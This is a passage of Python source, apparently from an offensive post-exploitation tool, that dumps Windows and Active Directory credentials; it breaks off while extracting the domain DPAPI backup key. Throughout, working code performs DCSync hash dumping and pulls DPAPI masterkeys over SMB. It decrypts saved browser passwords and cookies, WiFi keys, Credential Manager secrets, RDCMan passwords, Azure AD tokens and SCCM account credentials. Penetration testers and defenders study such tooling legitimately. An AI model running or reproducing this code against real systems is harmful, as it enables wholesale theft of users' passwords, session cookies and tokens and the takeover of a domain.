    if not DSREP_BIN or not os.path.exists(DSREP_BIN):
        out.append('\n[!] Dsrep binary not found — skipping NTDS/DCSync dump')
        return

    out.append('\n[*] Dumping Domain Credentials (DCSync via Dsrep / MS-DRSR)')
    out.append('-' * 60)

    filter_user     = getattr(args, 'just_dc_user', None)
    fallback_domain = args.domain
    domain_map = {} if getattr(args, 'no_dn', False) else _build_domain_map(hostname, auth, verbose=verbose)

    if filter_user:
        ldap_raw = _ldap('query', auth, hostname,
                         [f'(sAMAccountName={filter_user})', '-ConsoleOutputStyle', 'Csv'],
                         verbose=verbose)
        dns = []
        for row in csv.DictReader(io.StringIO(ldap_raw)):
            dn = row.get('EntryName', '').strip().strip('"')
            if dn:
                dns.append(dn)
        if not dns:
            out.append(f'  (user {filter_user!r} not found via LDAP)')
            return
        target_args = [hostname, dns[0], '-Spnego']
    else:
        target_args = [hostname, '-Spnego']

    raw, _ = _run(DSREP_BIN, 'rep', auth,
                  target_args + [
                      '-OutputFields', 'samAccountName,', 'objectSid,',
                      'unicodePwd,', 'ntPwdHistory,', 'lmPwdHistory',
                      '-ConsoleOutputStyle', 'Json',
                  ],
                  verbose=verbose, timeout=300)

    count, seen = 0, set()
    for obj in _parse_dsrep_json(raw):
        sam = obj['sam']
        if not sam or sam in seen:
            continue
        seen.add(sam)
        rid    = obj['rid']
        nt     = obj['nt']
        domain = domain_map.get(sam.lower(), fallback_domain)
        prefix = f'{domain}\\' if domain else ''
        out.append(f'{prefix}{sam}:{rid}:{EMPTY_LM}:{nt}:::')
        nt_hashes.append(nt)
        count += 1
        for i, h in enumerate(obj['nt_history'][1:], 1):
            out.append(f'{prefix}{sam}_history{i}:{rid}:{EMPTY_LM}:{h}:::')

    if count == 0:
        out.append('  (no hashes extracted — run with -v for details)')


# ── DPAPI: SMB file collection ────────────────────────────────────────────────

def _smb_pull_file(unc: str, dest: str, auth: list, verbose: bool = False) -> bool:
    extra = ['-BackupSemantics', unc, dest]
    _, rc = _smb('get', auth, extra, verbose, timeout=60)
    return rc == 0


def _smb_ls(unc: str, auth: list, depth: int = 0, verbose: bool = False) -> list:
    """List a remote directory. Uses JSON output to avoid dropping hidden/system files."""
    extra = ['-BackupSemantics', '-ConsoleOutputStyle', 'Json', '-Depth', str(depth), unc]
    out, _ = _smb('ls', auth, extra, verbose, timeout=60)
    rows = parse_titanis_json(out)
    return [(r.get('RelativePath') or '').strip() for r in rows if r.get('RelativePath')]


def _collect_dpapi_files(host: str, auth: list, workdir: str, verbose: bool) -> dict:
    """Pull DPAPI-relevant files from host via Smb2Client into workdir."""
    result = {'sys_mks_root': [], 'sys_mks_user': [], 'user_mks': {}, 'credman': {},
              'chrome': {}, 'edge': {}, 'brave': {}, 'user_sids': {},
              'wifi_profiles': [], 'wam_tokens': {}, 'rdcman': {}}

    _GUID_RE = re.compile(r'^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}'
                          r'-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$', re.I)

    def pull_file(remote_path: str, local_path: str) -> bool:
        os.makedirs(os.path.dirname(local_path), exist_ok=True)
        return _smb_pull_file(remote_path, local_path, auth, verbose)

    def ls(unc: str, depth: int = 0) -> list:
        return _smb_ls(unc, auth, depth, verbose)

    def pull_cred_dir(unc_base: str, label: str) -> list:
        paths = []
        for blob_name in ls(unc_base):
            blob_name = blob_name.split('\\')[-1]
            if not blob_name or blob_name in ('.', '..'):
                continue
            local = os.path.join(workdir, 'creds', label, blob_name)
            if pull_file(unc_base + '\\' + blob_name, local):
                paths.append(local)
        return paths

    sys_protect = rf'\\{host}\C$\Windows\System32\Microsoft\Protect\S-1-5-18'
    for entry in ls(sys_protect, depth=1):
        if not entry or entry in ('.', '..', 'BK-S-1-5-18', 'Preferred'):
            continue
        name = entry.split('\\')[-1]
        if _GUID_RE.match(name):
            local = os.path.join(workdir, 'sys_mks', 'root', name)
            if pull_file(sys_protect + '\\' + name, local):
                result['sys_mks_root'].append(local)
        elif name.lower() == 'user':
            for sub in ls(sys_protect + '\\User', depth=0):
                sub_name = sub.split('\\')[-1]
                if _GUID_RE.match(sub_name):
                    local = os.path.join(workdir, 'sys_mks', 'user', sub_name)
                    if pull_file(sys_protect + '\\User\\' + sub_name, local):
                        result['sys_mks_user'].append(local)

    sys_cred_paths = [
        (rf'\\{host}\C$\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials',  'sys_local'),
        (rf'\\{host}\C$\Windows\System32\config\systemprofile\AppData\Roaming\Microsoft\Credentials', 'sys_roam'),
        (rf'\\{host}\C$\Windows\ServiceProfiles\LocalService\AppData\Local\Microsoft\Credentials',    'lsvc_local'),
        (rf'\\{host}\C$\Windows\ServiceProfiles\LocalService\AppData\Roaming\Microsoft\Credentials',  'lsvc_roam'),
        (rf'\\{host}\C$\Windows\ServiceProfiles\NetworkService\AppData\Local\Microsoft\Credentials',  'nsvc_local'),
    ]
    sys_creds = []
    for unc, label in sys_cred_paths:
        sys_creds.extend(pull_cred_dir(unc, label))
    if sys_creds:
        result['credman']['[SYSTEM]'] = sys_creds

    wifi_base = rf'\\{host}\C$\ProgramData\Microsoft\Wlansvc\Profiles\Interfaces'
    for iface_entry in ls(wifi_base):
        iface_name = iface_entry.split('\\')[-1]
        if not _GUID_RE.match(iface_name):
            continue
        iface_unc = wifi_base + '\\' + iface_name
        for xml_entry in ls(iface_unc):
            xml_name = xml_entry.split('\\')[-1]
            if not xml_name.lower().endswith('.xml'):
                continue
            local_xml = os.path.join(workdir, 'wifi', iface_name, xml_name)
            if pull_file(iface_unc + '\\' + xml_name, local_xml):
                result['wifi_profiles'].append(local_xml)

    skip_names = {'All Users', 'Default', 'Default User', 'Public', 'desktop.ini', '.', '..'}
    user_names = [n for n in ls(rf'\\{host}\C$\Users') if n and n not in skip_names]

    for username in user_names:
        base = rf'\\{host}\C$\Users\{username}'
        udir = os.path.join(workdir, 'users', username)

        protect_unc = base + r'\AppData\Roaming\Microsoft\Protect'
        sid_dirs    = [e for e in ls(protect_unc) if e.startswith('S-1-5-')]
        user_mks    = []
        for sid in sid_dirs:
            result['user_sids'][username] = sid
            sid_unc = protect_unc + '\\' + sid
            for mk_name in ls(sid_unc):
                mk_name = mk_name.split('\\')[-1]
                if _GUID_RE.match(mk_name):
                    local = os.path.join(udir, 'protect', sid, mk_name)
                    if pull_file(sid_unc + '\\' + mk_name, local):
                        user_mks.append(local)
        if user_mks:
            result['user_mks'][username] = user_mks

        cred_paths = []
        for cred_sub in (r'\AppData\Roaming\Microsoft\Credentials',
                         r'\AppData\Local\Microsoft\Credentials'):
            for blob_name in ls(base + cred_sub):
                blob_name = blob_name.split('\\')[-1]
                if not blob_name or blob_name in ('.', '..'):
                    continue
                local = os.path.join(udir, 'creds', blob_name)
                if pull_file(base + cred_sub + '\\' + blob_name, local):
                    cred_paths.append(local)
        if cred_paths:
            result['credman'][username] = cred_paths

        for bkey, bbranch, bdir in [
            ('chrome', r'\AppData\Local\Google\Chrome\User Data',               'chrome'),
            ('edge',   r'\AppData\Local\Microsoft\Edge\User Data',               'edge'),
            ('brave',  r'\AppData\Local\BraveSoftware\Brave-Browser\User Data',  'brave'),
        ]:
            bbase = base + bbranch
            b_ls  = os.path.join(udir, bdir, 'Local_State')
            b_ld  = os.path.join(udir, bdir, 'Login_Data')
            ok_ls = pull_file(bbase + r'\Local State',        b_ls)
            ok_ld = pull_file(bbase + r'\Default\Login Data', b_ld)
            if ok_ls or ok_ld:
                result[bkey][username] = {
                    'local_state': b_ls if ok_ls else None,
                    'login_data':  b_ld if ok_ld else None,
                }
                for cookie_rel in (r'\Default\Network\Cookies', r'\Default\Cookies'):
                    b_ck = os.path.join(udir, bdir, 'Cookies')
                    if pull_file(bbase + cookie_rel, b_ck):
                        result[bkey][username]['cookies'] = b_ck
                        break

        packages_base = base + r'\AppData\Local\Packages'
        for pkg_entry in ls(packages_base):
            pkg_short = pkg_entry.split('\\')[-1]
            if not pkg_short.lower().startswith('microsoft.aad.brokerplugin'):
                continue
            tbres_dir = packages_base + '\\' + pkg_short + r'\AC\TokenBroker\Cache'
            user_wam  = result['wam_tokens'].setdefault(username, [])
            for tbres_entry in ls(tbres_dir):
                tbres_name = tbres_entry.split('\\')[-1]
                if not tbres_name.lower().endswith('.tbres'):
                    continue
                local_tbres = os.path.join(udir, 'wam', tbres_name)
                if pull_file(tbres_dir + '\\' + tbres_name, local_tbres):
                    user_wam.append(local_tbres)

        for rdcman_rel in (
            r'\AppData\Local\Microsoft\Remote Desktop Connection Manager\RDCMan.settings',
            r'\Documents\RDCMan.settings',
        ):
            local_rdcman = os.path.join(udir, 'rdcman', 'RDCMan.settings')
            if pull_file(base + rdcman_rel, local_rdcman):
                result['rdcman'][username] = local_rdcman
                break

    return result


# ── DPAPI: Chrome / Edge decryption ──────────────────────────────────────────

_CHROME_KEY_RESULT_DPAPI = 'dpapi'
_CHROME_KEY_RESULT_APPB  = 'appb'
_CHROME_KEY_RESULT_NONE  = 'none'


def _chrome_aes_key(local_state_path: str, masterkeys: dict) -> tuple:
    """Return (aes_key_bytes_or_None, key_type_str).

    key_type_str is one of:
      'dpapi'   — classic DPAPI-wrapped key, decrypted successfully
      'appb'    — Chrome 127+ App-Bound Key (machine DPAPI), decrypted successfully
      'appb_no_mk' — APPB but machine masterkeys unavailable / decrypt failed
      'dpapi_no_mk' — DPAPI but user masterkey unavailable / decrypt failed
      'none'    — Local State missing or no encrypted_key field
    """
    if not local_state_path or not os.path.isfile(local_state_path):
        return None, _CHROME_KEY_RESULT_NONE
    try:
        with open(local_state_path, 'r', encoding='utf-8', errors='replace') as f:
            ls = json.load(f)
        b64 = ls.get('os_crypt', {}).get('encrypted_key', '')
        if not b64:
            return None, _CHROME_KEY_RESULT_NONE
        raw = base64.b64decode(b64)

        if raw.startswith(b'DPAPI'):
            plain = _blob_decrypt(raw[5:], masterkeys)
            if plain and len(plain) >= 32:
                return plain[:32], _CHROME_KEY_RESULT_DPAPI
            return None, 'dpapi_no_mk'

        if raw.startswith(b'APPB'):
            # Chrome 127+ App-Bound Encryption: machine-context CryptProtectData
            # (CRYPTPROTECT_LOCAL_MACHINE) wraps the 32-byte AES-256 browser key.
            # We already hold machine masterkeys from DPAPI_SYSTEM — decrypt offline.
            plain = _blob_decrypt(raw[4:], masterkeys)
            if plain and len(plain) >= 32:
                return plain[-32:], _CHROME_KEY_RESULT_APPB
            return None, 'appb_no_mk'

        return None, _CHROME_KEY_RESULT_NONE
    except Exception:
        return None, _CHROME_KEY_RESULT_NONE


def _chrome_decrypt_value(enc: bytes, aes_key: bytes, masterkeys: dict) -> str:
    if enc[:3] in (b'v10', b'v11') and aes_key:
        try:
            return AESGCM(aes_key).decrypt(enc[3:15], enc[15:], None).decode('utf-8', errors='replace')
        except Exception:
            pass
    plain = _blob_decrypt(enc, masterkeys)
    return plain.decode('utf-8', errors='replace').rstrip('\x00') if plain else None


# ── DPAPI: SCCM Network Access Account ───────────────────────────────────────

def _dump_sccm_naa(host: str, auth: list, masterkeys: dict, out: list, verbose: bool = False):
    """Extract SCCM/MECM Network Access Account credentials from WMI."""
    import re as _re

    if not WMI_BIN or not os.path.exists(WMI_BIN):
        return

    server_name = host
    raw_cn = _reg('list', auth, host,
                  ['HKLM\\SYSTEM\\CurrentControlSet\\Control\\ComputerName\\ComputerName',
                   '-IncludeData'], verbose)
    for line in raw_cn.splitlines():
        parts = line.split()
        if len(parts) >= 4 and parts[0] == 'ComputerName' and parts[1] == 'Value':
            server_name = parts[3]
            break

    wmi_auth = auth + (['-HostAddress', host] if server_name != host else [])

    for ns in ('root\\ccm\\Policy\\Machine\\ActualConfig',
               'root\\ccm\\Policy\\Machine\\RequestedConfig'):
        raw, rc = _run(
            WMI_BIN, 'query', wmi_auth,
            [server_name, 'SELECT NetworkAccessUsername, NetworkAccessPassword '
             'FROM CCM_NetworkAccessAccount',
             '-Namespace', ns, '-ConsoleOutputStyle', 'Json'],
            verbose, timeout=30)
        if rc != 0:
            continue
        rows = parse_titanis_json(raw)
        if not rows:
            continue

        naa = {}
        for row in rows:
            for role, field in [('Username', 'NetworkAccessUsername'),
                                 ('Password', 'NetworkAccessPassword')]:
                xml_val = row.get(field, '')
                if not xml_val:
                    continue
                m = _re.search(r'<!\[CDATA\[([0-9A-Fa-f]+)\]\]>', xml_val)
                if not m:
                    continue
                blob_bytes = bytes.fromhex(m.group(1))
                for offset in (4, 0):
                    plain = _blob_decrypt(blob_bytes[offset:], masterkeys)
                    if plain:
                        try:
                            val = plain.decode('utf-16-le', errors='replace').rstrip('\x00').strip()
                        except Exception:
                            val = plain.hex()
                        naa[role] = val or ''
                        break

        if naa:
            out.append('\n[*] SCCM Network Access Account')
            out.append('-' * 60)
            u = naa.get('Username', '')
            pw = naa.get('Password', '')
            if u or pw:
                out.append(f'  Username: {u}')
                out.append(f'  Password: {pw}')
            else:
                out.append('  (configured but credentials are blank)')

        # Collection variables — often contain deployment credentials
        raw_cv, rc_cv = _run(
            WMI_BIN, 'query', wmi_auth,
            [server_name,
             'SELECT CollectionVariableName, CollectionVariableValue FROM CCM_CollectionVariable',
             '-Namespace', ns, '-ConsoleOutputStyle', 'Json'],
            verbose, timeout=30)
        if rc_cv == 0:
            try:
                cv_rows = parse_titanis_json(raw_cv)
                if cv_rows:
                    out.append('\n[*] SCCM Collection Variables')
                    out.append('-' * 60)
                    for row in cv_rows:
                        name = (row.get('CollectionVariableName', '') or '').strip()
                        val  = (row.get('CollectionVariableValue', '') or '').strip()
                        if name:
                            out.append(f'  {name}: {val}')
            except Exception:
                pass

        # TS environment variables
        raw_ts, rc_ts = _run(
            WMI_BIN, 'query', wmi_auth,
            [server_name,
             'SELECT TSEnvironmentVariableName, TSEnvironmentVariableValue '
             'FROM CCM_TSEnvironmentVariable',
             '-Namespace', ns, '-ConsoleOutputStyle', 'Json'],
            verbose, timeout=30)
        if rc_ts == 0:
            try:
                ts_rows = parse_titanis_json(raw_ts)
                if ts_rows:
                    out.append('\n[*] SCCM Task Sequence Variables')
                    out.append('-' * 60)
                    for row in ts_rows:
                        name = (row.get('TSEnvironmentVariableName', '') or '').strip()
                        val  = (row.get('TSEnvironmentVariableValue', '') or '').strip()
                        if name:
                            out.append(f'  {name}: {val}')
            except Exception:
                pass
        return


# ── Task Scheduler run-as credential visibility ───────────────────────────────

def _dump_task_scheduler(host: str, auth: list, workdir: str, out: list,
                         verbose: bool = False):
    """Pull task XMLs via SMB, report tasks with stored run-as credentials.

    Passwords are NOT separately encrypted here — they land in LSA secrets
    (_SC_ entries, already dumped by --lsa) or in Credential Manager blobs
    (already decrypted by --dpapi).  This function shows the task-to-account
    mapping so the operator knows which LSA/CredMan entry belongs to what task.
    """
    import xml.etree.ElementTree as ET

    tasks_unc  = rf'\\{host}\C$\Windows\System32\Tasks'
    local_root = os.path.join(workdir, 'tasks')
    os.makedirs(local_root, exist_ok=True)

    # Recursive listing: walk up to 6 levels deep (tasks nest by folder path)
    def _ls_r(unc: str, depth: int = 0) -> list[str]:
        if depth > 6:
            return []
        entries = _smb_ls(unc, auth, 0, verbose)
        files   = []
        for e in entries:
            name = e.split('\\')[-1]
            if not name or name in ('.', '..'):
                continue
            child = unc + '\\' + name
            # Task XML files have no extension on disk
            if '.' not in name:
                # Could be a folder or a task file — pull and try to parse
                files.append(child)
            else:
                # Folders that look like task category dirs
                files.extend(_ls_r(child, depth + 1))
        return files

    all_paths = _ls_r(tasks_unc)

    # NS used in task XML files
    _NS = '{http://schemas.microsoft.com/windows/2004/02/mit/task}'

    interesting = []  # list of (task_name, run_as_user, logon_type)

    for remote_path in all_paths:
        task_name = remote_path.replace(tasks_unc, '').lstrip('\\')
        local     = os.path.join(local_root, task_name.replace('\\', '_'))
        if not _smb_pull_file(remote_path, local, auth, verbose):
            continue
        try:
            data = open(local, 'rb').read()
            # Task files are UTF-16-LE with BOM or UTF-8
            try:
                text = data.decode('utf-16-le')
                if text.startswith('\ufeff'):
                    text = text[1:]
            except UnicodeDecodeError:
                text = data.decode('utf-8', errors='replace')

            root = ET.fromstring(text)
            # Look under Principals/Principal
            for principal in root.iter(f'{_NS}Principal'):
                uid_el     = principal.find(f'{_NS}UserId')
                logon_el   = principal.find(f'{_NS}LogonType')
                uid        = (uid_el.text   or '').strip() if uid_el   is not None else ''
                logon_type = (logon_el.text or '').strip() if logon_el is not None else ''

                # Skip SYSTEM / built-in service accounts
                skip = {'SYSTEM', 'NT AUTHORITY\\SYSTEM', 'NT AUTHORITY\\LOCALSERVICE',
                        'NT AUTHORITY\\NETWORKSERVICE', 'S-1-5-18', 'S-1-5-19', 'S-1-5-20',
                        'LOCAL SERVICE', 'NETWORK SERVICE', ''}
                if uid.upper() in {s.upper() for s in skip}:
                    continue
                # InteractiveToken = no stored password; Password/S4U = stored
                if logon_type.lower() not in ('password', 's4u', ''):
                    continue
                interesting.append((task_name, uid, logon_type or 'unknown'))
        except Exception:
            pass

    if not interesting:
        return

    out.append('\n[*] Scheduled Task Run-As Credentials')
    out.append('-' * 60)
    out.append('    Passwords in LSA secrets (_SC_<task>) or Credential Manager blobs above')
    for task_name, uid, logon_type in sorted(interesting):
        out.append(f'  Task:      {task_name}')
        out.append(f'  RunAs:     {uid}')
        out.append(f'  LogonType: {logon_type}')
        out.append('')


# ── DPAPI: Browser passwords ──────────────────────────────────────────────────

_KEY_FAIL_HINT = {
    'dpapi_no_mk':  'user masterkey not decrypted — run: titan dump --backupkey -t <DC>, '
                    'then --dpapi-backupkey <pem> on this target',
    'appb_no_mk':   'Chrome 127+ App-Bound Key — machine masterkey unavailable; '
                    'ensure DPAPI_SYSTEM was dumped (SAM+LSA first, then --dpapi)',
    'none':         'Local State missing or no encrypted_key field',
}


def _dump_browser_passwords(browser_files: dict, masterkeys: dict, browser: str, out: list):
    header_printed = False
    for username, info in browser_files.items():
        aes_key, key_type = _chrome_aes_key(info.get('local_state'), masterkeys)
        login_data = info.get('login_data')
        if not login_data or not os.path.isfile(login_data):
            continue
        tmp = login_data + '.tmp'
        try:
            shutil.copy2(login_data, tmp)
            conn = sqlite3.connect(tmp)
            rows = conn.execute(
                'SELECT origin_url, username_value, password_value FROM logins'
            ).fetchall()
            conn.close()
        except Exception:
            continue
        finally:
            try:
                os.remove(tmp)
            except Exception:
                pass

        creds = []
        for url, uname, enc_pw in rows:
            if not enc_pw:
                continue
            pw = _chrome_decrypt_value(bytes(enc_pw), aes_key, masterkeys)
            if pw is None and key_type in _KEY_FAIL_HINT:
                pw = f'[encrypted — {_KEY_FAIL_HINT[key_type]}]'
            elif pw is None:
                pw = '[encrypted — masterkey missing]'
            creds.append((url, uname, pw))

        if creds:
            if not header_printed:
                out.append(f'\n[*] {browser} Saved Passwords')
                out.append('-' * 60)
                header_printed = True
            key_tag = f'  [key: {key_type}]' if key_type else ''
            out.append(f'\n  User profile: {username}{key_tag}')
            for url, uname, pw in creds:
                out.append(f'  URL:      {url}')
                out.append(f'  Username: {uname}')
                out.append(f'  Password: {pw}')


# ── DPAPI: Browser cookies ───────────────────────────────────────────────────

def _dump_browser_cookies(browser_files: dict, masterkeys: dict, browser: str, out: list):
    header_printed = False
    for username, info in browser_files.items():
        aes_key, key_type = _chrome_aes_key(info.get('local_state'), masterkeys)
        cookies_db = info.get('cookies')
        if not cookies_db or not os.path.isfile(cookies_db):
            continue
        tmp = cookies_db + '.tmp'
        try:
            shutil.copy2(cookies_db, tmp)
            conn = sqlite3.connect(tmp)
            rows = conn.execute(
                'SELECT host_key, name, encrypted_value, expires_utc '
                'FROM cookies WHERE encrypted_value IS NOT NULL'
            ).fetchall()
            conn.close()
        except Exception:
            continue
        finally:
            try:
                os.remove(tmp)
            except Exception:
                pass

        creds = []
        encrypted_count = 0
        for host_key, name, enc_val, expires in rows:
            if not enc_val:
                continue
            val = _chrome_decrypt_value(bytes(enc_val), aes_key, masterkeys)
            if val:
                session = expires == 0
                creds.append((host_key, name, val, session))
            else:
                encrypted_count += 1

        if creds or encrypted_count:
            if not header_printed:
                out.append(f'\n[*] {browser} Cookies')
                out.append('-' * 60)
                header_printed = True
            key_tag = f'  [key: {key_type}]' if key_type else ''
            out.append(f'\n  User profile: {username}{key_tag}')
            if creds:
                out.append(f'  ({len(creds)} cookie(s) decrypted)')
                for host_key, name, val, session in creds:
                    sess_tag = '  [session]' if session else ''
                    out.append(f'  {host_key}  {name}={val[:120]}{"…" if len(val) > 120 else ""}{sess_tag}')
            if encrypted_count:
                hint = _KEY_FAIL_HINT.get(key_type, 'masterkey missing')
                out.append(f'  [{encrypted_count} cookie(s) encrypted — {hint}]')


# ── DPAPI: WiFi profiles ──────────────────────────────────────────────────────

def _dump_wifi_profiles(wifi_files: list, masterkeys: dict, out: list):
    """Decrypt WiFi profile XML files pulled via Smb2Client."""
    import xml.etree.ElementTree as ET
    header_printed = False
    for path in wifi_files:
        try:
            with open(path, 'rb') as f:
                data = f.read()
            root = ET.fromstring(data)
        except Exception:
            continue

        # Strip XML namespace for simpler XPath
        for elem in root.iter():
            if '}' in elem.tag:
                elem.tag = elem.tag.split('}', 1)[1]

        ssid_node = root.find('.//SSID/name')
        ssid = ssid_node.text.strip() if ssid_node is not None else os.path.basename(path).replace('.xml', '')
        auth_node = root.find('.//authentication')
        auth_type = auth_node.text.strip() if auth_node is not None else 'unknown'

        if not header_printed:
            out.append('\n[*] WiFi Profile Credentials')
            out.append('-' * 60)
            header_printed = True
        out.append(f'\n  SSID: {ssid}  [{auth_type}]')

        protected_node = root.find('.//sharedKey/protected')
        key_node       = root.find('.//sharedKey/keyMaterial')
        if protected_node is not None and key_node is not None:
            protected = (protected_node.text or '').strip().lower() == 'true'
            key_hex   = (key_node.text or '').strip()
            if protected and key_hex:
                try:
                    plain = _blob_decrypt(bytes.fromhex(key_hex), masterkeys)
                    if plain:
                        try:
                            psk = plain.decode('utf-16-le', errors='replace').rstrip('\x00').strip()
                        except Exception:
                            psk = plain.decode('utf-8', errors='replace').rstrip('\x00').strip()
                        out.append(f'  PSK:  {psk}')
                    else:
                        out.append('  PSK:  [encrypted — machine masterkey unavailable]')
                except Exception as e:
                    out.append(f'  PSK:  [parse error: {e}]')
            elif not protected and key_hex:
                out.append(f'  PSK:  {key_hex}  (plaintext)')


# ── DPAPI: WAM / Azure AD token broker ───────────────────────────────────────

_DPAPI_PROVIDER_BYTES = bytes.fromhex('D08C9DDF011511D18C7A00C04FC297EB')


def _parse_tbres(data: bytes, masterkeys: dict) -> dict:
    """Extract Azure AD tokens from a WAM .tbres file via DPAPI blob scan."""
    idx = data.find(_DPAPI_PROVIDER_BYTES)
    if idx < 8:
        return None
    # Back up over cbHeader(4) + dwVersion(4) which precede the provider GUID
    blob_start = idx - 8
    plain = _blob_decrypt(data[blob_start:], masterkeys)
    if not plain:
        return None
    json_start = plain.find(b'{')
    if json_start < 0:
        return None
    try:
        return json.loads(plain[json_start:].decode('utf-8', errors='replace'))
    except Exception:
        return None


def _dump_wam_tokens(wam_files: dict, masterkeys: dict, out: list):
    header_printed = False
    for username, paths in wam_files.items():
        for path in paths:
            try:
                data = open(path, 'rb').read()
            except Exception:
                continue
            tok = _parse_tbres(data, masterkeys)
            if not tok:
                continue
            if not header_printed:
                out.append('\n[*] Azure AD / WAM Tokens (TBRES)')
                out.append('-' * 60)
                header_printed = True
            account    = tok.get('account', {}) or {}
            user_id    = (account.get('username') or tok.get('username') or
                          tok.get('preferred_username', ''))
            home_id    = account.get('home_account_id', '') or ''
            tenant     = home_id.split('.')[1] if '.' in home_id else tok.get('tenant_id', '')
            access_tok = tok.get('access_token', '') or tok.get('secret', '')
            refresh_tok = tok.get('refresh_token', '')
            out.append(f'\n  User profile: {username}')
            if user_id:   out.append(f'  Account:      {user_id}')
            if tenant:    out.append(f'  Tenant:       {tenant}')
            if refresh_tok:
                out.append(f'  RefreshToken: {refresh_tok[:100]}{"…" if len(refresh_tok) > 100 else ""}')
            if access_tok:
                out.append(f'  AccessToken:  {access_tok[:100]}{"…" if len(access_tok) > 100 else ""}')


# ── DPAPI: RDCMan saved credentials ──────────────────────────────────────────

def _dump_rdcman(rdcman_files: dict, masterkeys: dict, out: list):
    import xml.etree.ElementTree as ET
    header_printed = False
    for username, path in rdcman_files.items():
        try:
            with open(path, 'rb') as f:
                data = f.read()
            root = ET.fromstring(data)
        except Exception:
            continue

        creds = []
        for cred_elem in root.iter('logonCredentials'):
            pw_elem  = cred_elem.find('.//password')
            usr_elem = cred_elem.find('.//username')
            dom_elem = cred_elem.find('.//domain')
            if pw_elem is None or not pw_elem.text:
                continue
            try:
                blob  = base64.b64decode(pw_elem.text.strip())
                plain = _blob_decrypt(blob, masterkeys)
                if plain:
                    try:
                        pw = plain.decode('utf-16-le', errors='replace').rstrip('\x00')
                    except Exception:
                        pw = plain.decode('utf-8', errors='replace').rstrip('\x00')
                    dom  = (dom_elem.text  or '').strip() if dom_elem  is not None else ''
                    user = (usr_elem.text  or '').strip() if usr_elem  is not None else ''
                    creds.append((dom, user, pw))
            except Exception:
                continue

        if creds:
            if not header_printed:
                out.append('\n[*] RDCMan Saved Credentials')
                out.append('-' * 60)
                header_printed = True
            out.append(f'\n  User profile: {username}')
            for dom, user, pw in creds:
                prefix = f'{dom}\\' if dom else ''
                out.append(f'  Account:  {prefix}{user}')
                out.append(f'  Password: {pw}')


# ── DPAPI: Credential Manager ─────────────────────────────────────────────────

def _parse_credman_struct(data: bytes) -> dict:
    """Parse a decrypted Windows CREDENTIAL binary structure."""
    try:
        from impacket.dpapi import CREDENTIAL_BLOB
        cred = CREDENTIAL_BLOB(data)
        target = cred['Target'].decode('utf-16le').rstrip('\x00')
        username = cred['Username'].decode('utf-16le').rstrip('\x00')
        secret_raw = cred['Unknown3']
        try:
            secret = secret_raw.decode('utf-16le').rstrip('\x00')
        except UnicodeDecodeError:
            secret = secret_raw.decode('latin-1')
        if not secret:
            secret = '[empty]'
        return {'target': target, 'username': username, 'secret': secret}
    except Exception:
        return None


def _credman_blob_decrypt(raw: bytes, masterkeys: dict):
    for blob in (raw[12:], raw):
        plain = _blob_decrypt(blob, masterkeys)
        if plain:
            return plain
    return None


def _is_internal_token(cred: dict) -> bool:
    target = cred.get('target', '')
    if 'virtualapp/didlogical' in target:
        return True
    if not target and not cred.get('username', ''):
        return True
    return False


def _dump_credman(credman_files: dict, masterkeys: dict, out: list):
    header_printed = False
    for profile_label, paths in credman_files.items():
        for path in paths:
            try:
                raw = open(path, 'rb').read()
            except Exception:
                continue
            plain = _credman_blob_decrypt(raw, masterkeys)
            if not plain:
                continue
            cred = _parse_credman_struct(plain)
            if not cred or _is_internal_token(cred):
                continue
            if not header_printed:
                out.append('\n[*] Windows Credential Manager')
                out.append('-' * 60)
                header_printed = True
            out.append(f'\n  [{profile_label}]')
            out.append(f'  Target:   {cred["target"]}')
            out.append(f'  Username: {cred["username"]}')
            out.append(f'  Password: {cred["secret"]}')


# ── DPAPI: Domain backup key ──────────────────────────────────────────────────

def _dump_backupkey(host: str, args, auth: list, out: list):
    """Extract domain DPAPI backup key from DC via LSARPC, save as PEM."""
    # TODO: replace with Titanis Lsa once it supports retrieveprivatedata
    print('[!] --backupkey still goes through impacket LSARPC', file=sys.stderr)
    try:
        from impacket.dcerpc.v5 import transport as _transport, lsad as _lsad
        from impacket import crypto as _impcrypto
        from impacket.dpapi import PREFERRED_BACKUP_KEY as _PBKEY
        from cryptography.hazmat.primitives.asymmetric.rsa import RSAPrivateNumbers, RSAPublicNumbers
        from cryptography.hazmat.primitives.serialization import (
            Encoding, PrivateFormat, NoEncryption)
        import struct, uuid
    except ImportError as e:
        out.append(f'[!] --backupkey requires impacket: {e}')
        return

    out.append(f'\n[*] Extracting DPAPI domain backup key from {host}')

    username = auth[auth.index('-UserName') + 1]
    domain   = auth[auth.index('-UserDomain') + 1] if '-UserDomain' in auth else ''
    password = auth[auth.index('-Password') + 1]   if '-Password'  in auth else ''
    nt_hash  = auth[auth.index('-NtlmHash') + 1]   if '-NtlmHash'  in auth else ''
    aes_key  = auth[auth.index('-AesKey') + 1]      if '-AesKey'   in auth else ''
    lm_hash  = 'aad3b435b51404eeaad3b435b51404ee'

    try:
        if aes_key or (getattr(args, 'kerberos', False)
                       and (getattr(args, 'ticket_cache', None)
                            or getattr(args, 'tgt', None))):
            from impacket.smbconnection import SMBConnection
            smb_conn = SMBConnection(host, host, None, 445, timeout=10)
            tc = getattr(args, 'ticket_cache', None) or getattr(args, 'tgt', None)
            if tc:
                os.environ['KRB5CCNAME'] = tc
            smb_conn.kerberosLogin(username, password, domain,
                                   '', nt_hash, aes_key,
                                   getattr(args, 'kdc', None),
                                   useCache=bool(tc))
            rpc = _transport.SMBTransport(host, 445, r'\lsarpc')
            rpc.set_smb_connection(smb_conn)
        else:
            rpc = _transport.SMBTransport(
                host, 445, r'\lsarpc',
                username=username, password=password,
                domain=domain,
                lmhash=lm_hash if nt_hash else '',
                nthash=nt_hash)
        dce = rpc.get_dce_rpc()
        dce.connect()
        dce.bind(_lsad.MSRPC_UUID_LSAD)
        session_key = rpc.get_smb_connection().getSessionKey()

        resp   = _lsad.hLsarOpenPolicy2(dce)
        policy = resp['PolicyHandle']

        pref_enc   = _lsad.hLsarRetrievePrivateData(dce, policy, 'G$BCKUPKEY_PREFERRED')
        pref_plain = _impcrypto.decryptSecret(session_key, pref_enc)

        d1, d2, d3 = struct.unpack_from('<IHH', pref_plain[:8])
        d4 = pref_plain[8:16]
        guid = (f'{d1:08X}-{d2:04X}-{d3:04X}-'
                f'{d4[:2].hex().upper()}-{d4[2:].hex().upper()}')
        out.append(f'[*] Preferred backup key GUID: {guid}')

